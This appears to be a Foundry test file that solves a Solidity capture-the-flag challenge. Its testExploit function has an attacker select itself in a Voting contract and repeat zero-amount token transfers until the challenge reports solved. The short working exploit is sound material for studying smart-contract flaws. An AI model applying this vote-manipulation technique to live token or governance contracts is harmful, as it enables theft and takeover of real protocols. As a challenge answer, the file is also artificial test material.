// SPDX-License-Identifier: UNLICENSED
// Run: forge test --match-path test/Deploy.t.sol
pragma solidity ^0.8.13;

import {Test} from "forge-std/Test.sol";
import {Challenge} from "../src/Challenge.sol";
import {TokenCore} from "../src/TokenCore.sol";
import {Voting} from "../src/Voting.sol";

contract DeployTest is Test {
    Challenge public challenge;
    TokenCore public token;
    Voting public voting;

    address public deployer = address(0xA11CE);
    address public attacker = address(0xB0B);

    function setUp() public {
        vm.prank(deployer, deployer);
        challenge = new Challenge(10);
        token = challenge.token();
        voting = challenge.voting();
        vm.prank(deployer, deployer);
        token.setVoting(address(voting));
        assertEq(token.voting(), address(voting));
    }

    function testExploit() public {
        vm.startPrank(attacker);
        voting.select(attacker);

        for (uint256 i = 0; i < 11; i++) {
            token.transfer(address(voting), 0);
        }

        challenge.solve();
        vm.stopPrank();

        assertTrue(challenge.solved());
    }
}
